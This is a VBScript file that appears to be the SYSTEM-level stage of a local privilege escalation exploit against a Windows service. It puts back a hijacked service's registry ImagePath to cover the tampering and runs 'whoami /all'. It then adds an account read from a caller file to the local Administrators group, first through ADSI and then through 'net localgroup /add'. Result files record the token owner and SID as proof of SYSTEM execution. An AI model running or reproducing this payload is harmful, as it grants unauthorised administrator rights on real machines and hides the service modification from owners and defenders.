Option Explicit

Function DecodeUnicodeBase64(value)
    Dim document, node, stream
    Set document = CreateObject("MSXML2.DOMDocument.6.0")
    Set node = document.createElement("base64")
    node.DataType = "bin.base64"
    node.Text = value
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write node.nodeTypedValue
    stream.Position = 0
    stream.Type = 2
    stream.Charset = "unicode"
    DecodeUnicodeBase64 = stream.ReadText
    stream.Close
End Function

Dim fso, shell, network, root, marker, output, file, original, serviceName
Dim locator, cim, processes, process, owner, ownerDomain, ownerSid
Dim whoamiProcess, whoamiOutput, whoamiFile
Dim callerPath, callerSource, callerDomain, callerUser, groups, group, administratorsName
Dim netProcess, netOutput, netError, netResultFile, administrators, memberPath, memberVerified, adsiResult
Set fso = CreateObject("Scripting.FileSystemObject")
Set shell = CreateObject("WScript.Shell")
Set network = CreateObject("WScript.Network")
Set locator = CreateObject("WbemScripting.SWbemLocator")
Set cim = locator.ConnectServer(".", "root\cimv2")
root = fso.GetParentFolderName(WScript.ScriptFullName)
marker = fso.BuildPath(root, "WavesServiceLpeResult.txt")
output = fso.BuildPath(root, "WavesSystemVbsResult.txt")

If WScript.Arguments.Count >= 2 Then
    original = DecodeUnicodeBase64(WScript.Arguments(0))
    serviceName = DecodeUnicodeBase64(WScript.Arguments(1))
    shell.RegWrite "HKLM\SYSTEM\CurrentControlSet\Services\" & serviceName & "\ImagePath", original, "REG_EXPAND_SZ"
End If

whoamiOutput = ""
On Error Resume Next
Set whoamiProcess = shell.Exec(fso.BuildPath(shell.ExpandEnvironmentStrings("%WINDIR%"), "System32\whoami.exe") & " /all")
whoamiOutput = whoamiProcess.StdOut.ReadAll
If Err.Number <> 0 Then whoamiOutput = "whoami failed: " & Err.Description
Err.Clear
On Error GoTo 0
Set whoamiFile = fso.CreateTextFile(fso.BuildPath(root, "WavesWhoamiResult.txt"), True)
whoamiFile.Write whoamiOutput
whoamiFile.Close

callerPath = fso.BuildPath(root, "WavesCaller.txt")
If fso.FileExists(callerPath) Then
    Set callerSource = fso.OpenTextFile(callerPath, 1, False)
    callerDomain = Trim(callerSource.ReadLine)
    callerUser = Trim(callerSource.ReadLine)
    callerSource.Close
    administratorsName = ""
    Set groups = cim.ExecQuery("SELECT Name FROM Win32_Group WHERE LocalAccount=True AND SID='S-1-5-32-544'")
    For Each group In groups
        administratorsName = CStr(group.Name)
        Exit For
    Next

    netOutput = ""
    netError = ""
    adsiResult = ""
    memberVerified = False
    If Len(administratorsName) > 0 And Len(callerUser) > 0 Then
        On Error Resume Next
        memberPath = "WinNT://" & callerDomain & "/" & callerUser & ",user"
        Set administrators = GetObject("WinNT://./" & administratorsName & ",group")
        memberVerified = administrators.IsMember(memberPath)
        If Err.Number <> 0 Then
            adsiResult = "Initial membership check failed: " & Err.Description
            Err.Clear
        End If
        If Not memberVerified Then
            administrators.Add memberPath
            If Err.Number <> 0 Then
                adsiResult = adsiResult & vbCrLf & "ADSI add failed: " & Err.Description
                Err.Clear
            Else
                adsiResult = "ADSI add completed."
            End If
        End If
        Set administrators = Nothing
        Set administrators = GetObject("WinNT://./" & administratorsName & ",group")
        memberVerified = administrators.IsMember(memberPath)
        If Err.Number <> 0 Then
            adsiResult = adsiResult & vbCrLf & "ADSI verification failed: " & Err.Description
            Err.Clear
        End If
        If Not memberVerified Then
            Set netProcess = shell.Exec(Chr(34) & fso.BuildPath(shell.ExpandEnvironmentStrings("%WINDIR%"), "System32\net.exe") & Chr(34) & " localgroup " & Chr(34) & administratorsName & Chr(34) & " " & Chr(34) & callerDomain & "\" & callerUser & Chr(34) & " /add")
            netOutput = netProcess.StdOut.ReadAll
            netError = netProcess.StdErr.ReadAll
            Set administrators = Nothing
            Set administrators = GetObject("WinNT://./" & administratorsName & ",group")
            memberVerified = administrators.IsMember(memberPath)
        End If
        Err.Clear
        If Not memberVerified Then netError = netError & vbCrLf & "Final membership verification failed."
        Err.Clear
        On Error GoTo 0
    Else
        netError = "Unable to resolve the caller or the built-in Administrators group."
    End If
    Set netResultFile = fso.CreateTextFile(fso.BuildPath(root, "WavesAdminResult.txt"), True)
    netResultFile.WriteLine "caller=" & callerDomain & "\" & callerUser
    netResultFile.WriteLine "administratorsGroup=" & administratorsName
    netResultFile.WriteLine "memberVerified=" & memberVerified
    netResultFile.WriteLine adsiResult
    netResultFile.Write netOutput
    If Len(netError) > 0 Then netResultFile.Write vbCrLf & netError
    netResultFile.Close
End If

Set file = fso.CreateTextFile(marker, True)
file.WriteLine "account=" & shell.Environment("Process")("USERDOMAIN") & "\" & shell.Environment("Process")("USERNAME")
Set processes = cim.ExecQuery("SELECT * FROM Win32_Process WHERE Name='wscript.exe'")
For Each process In processes
    If InStr(1, CStr(process.CommandLine & ""), WScript.ScriptFullName, vbTextCompare) > 0 Then
        process.GetOwner owner, ownerDomain
        process.GetOwnerSid ownerSid
        file.WriteLine "tokenOwner=" & ownerDomain & "\" & owner
        file.WriteLine "tokenSid=" & ownerSid
        Exit For
    End If
Next
file.WriteLine "pid-host=wscript.exe"
file.WriteLine "targetService=" & serviceName
file.Close

Set file = fso.CreateTextFile(output, True)
file.WriteLine "account=" & shell.Environment("Process")("USERDOMAIN") & "\" & shell.Environment("Process")("USERNAME")
file.WriteLine "computer=" & network.ComputerName
file.WriteLine "pid-host=wscript.exe"
file.Close

' The initial launcher records the caller; this SYSTEM process adds that account to Administrators.
